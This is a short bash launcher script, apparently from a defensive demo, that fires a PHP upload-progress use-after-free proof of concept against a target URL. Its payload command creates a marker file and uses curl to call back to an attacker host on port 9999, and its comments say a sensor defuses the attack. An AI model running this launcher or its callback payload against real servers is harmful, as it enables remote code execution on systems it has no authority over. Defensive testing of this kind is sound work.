#!/bin/bash
# PHP2Shell RCE primitive — CVE-2026-109618 variant (outer
# post_bytes_processed zval stale-pointer).
# Fires Wiz's PoC618.py with a payload that WOULD drop /tmp/PWN_<tag> +
# call back to attacker:9999 if the forged zend_call_function actually
# dispatched.  On every binary we can legitimately obtain, it doesn't
# (see demo/README.md "Exploitation ceiling").
#
# Same multipart / 149×t[] / forged-fcall mechanics as attack-619-UAF.sh;
# the two scripts differ only in which cached zval* the stale pointer
# targets (outer vs inner, see the PoC docstrings).  The field-name
# mutation of php2shell_sensor --mode block prevents the vulnerable
# php_session_rfc1867_update() from running, so neither variant's forged
# chain is reached.  Attacker-visible outcome is HTTP 200 in all defense
# modes; defender-side proof lives in the sensor log (write_ret=0 under
# block) and verify-109618.sh (DEFUSED verdict).
#
# Run on ATTACKER.  Resolves PoC618.py relative to this script.
set -eu
HERE="$(cd "$(dirname "$0")" && pwd)"
TARGET_URL="${1:-http://192.0.2.5/webapp/upload.php}"
CALL_ADDR="${2:-0x7ffff66e9b90}"
ATTACKER_IP="${3:-192.0.2.4}"
TAG="rce$(date +%s)"   # alphanumeric only — PHP rejects underscores in SIDs

echo "[attack-618-UAF] firing PoC618 (upload-progress UAF, outer zval)"
echo "[attack-618-UAF]   target: $TARGET_URL  tag=$TAG"

CMD="touch /tmp/PWN_${TAG}; curl --max-time 2 -s http://${ATTACKER_IP}:9999/${TAG} >/dev/null 2>&1"
python3 "${HERE}/PoC618.py" "$TARGET_URL" --call "$CALL_ADDR" --sid "$TAG" --command "$CMD" 2>&1 \
    | awk '/^status|^bytes|^command_in_body/{print "[attack-618-UAF]   "$0}'
echo "[attack-618-UAF] delivered.  Run verify-109618.sh on target to confirm defused."
